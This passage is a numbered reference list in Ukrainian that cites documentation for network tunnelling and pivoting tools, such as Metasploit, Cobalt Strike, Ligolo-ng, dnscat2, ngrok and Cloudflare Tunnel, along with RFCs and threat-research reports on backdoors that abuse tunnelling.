- [7] [Посібник OpenBSD sshd_config](https://man.openbsd.org/sshd_config)
- [8] [Примітки до випуску OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [README sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: переміщення між мережами в Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Документація модуля socks_proxy Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Документація модуля autoroute Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: проксі SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: зворотне перенаправлення портів](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [README reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [README Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Короткий посібник Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Слухачі Ligolo-ng](https://docs.ligolo.ng/Listeners/)
- [19] [Локальний хост Ligolo-ng](https://docs.ligolo.ng/Localhost/)
- [20] [README rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [посібник socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [посібник PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [параметри командного рядка PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [команда portproxy інтерфейсу netsh від Microsoft](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [документація Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [правила проксифікації Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [посібник OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README iodine](https://code.kryo.se/iodine/README.html)
- [32] [README dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: доменні імена — реалізація та специфікація](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Ганс](https://code.gerade.org/hans/)
- [38] [README ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [інтерфейс командного рядка агента ngrok](https://ngrok.com/docs/agent/cli)
- [40] [вебінтерфейс перегляду ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [віртуальні хости ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [конфігурація агента ngrok v2](https://ngrok.com/docs/agent/config/v2)
- [43] [огляд Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Параметри джерела Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Налаштування Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Файл конфігурації Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Параметри запуску Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Основні поняття frp](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Шлюз тунелювання SSH у frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Документація з мережевої взаємодії QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [README wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Репозиторій вихідного коду BOFScale від NetSPI](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: хвостова мережа за CDN на основі BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn — команди CLI Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket — atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle: GhostContainer і тунелювання](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs — бекдор ClingSTUN для Linux зловживає загальнодоступною інфраструктурою STUN](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 — засоби обходу трансляції мережевих адрес (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 — вимоги до поведінки NAT для одноадресного UDP](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [README Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes — шкідливе ПЗ Kothamine використовує tailcat від Tailscale, щоб уникнути виявлення в мережі](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [README Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Конфігурація Yggdrasil: підключення до вузлів-учасників](https://yggdrasil-network.github.io/configuration.html)
- [66] [FAQ Yggdrasil: анонімність і підключення до вузлів-учасників](https://yggdrasil-network.github.io/faq.html)
- [67] [Дослідження ESET: бекдор MythicRatatoskr із підтримкою Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research — Не все те золото, що блищить](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
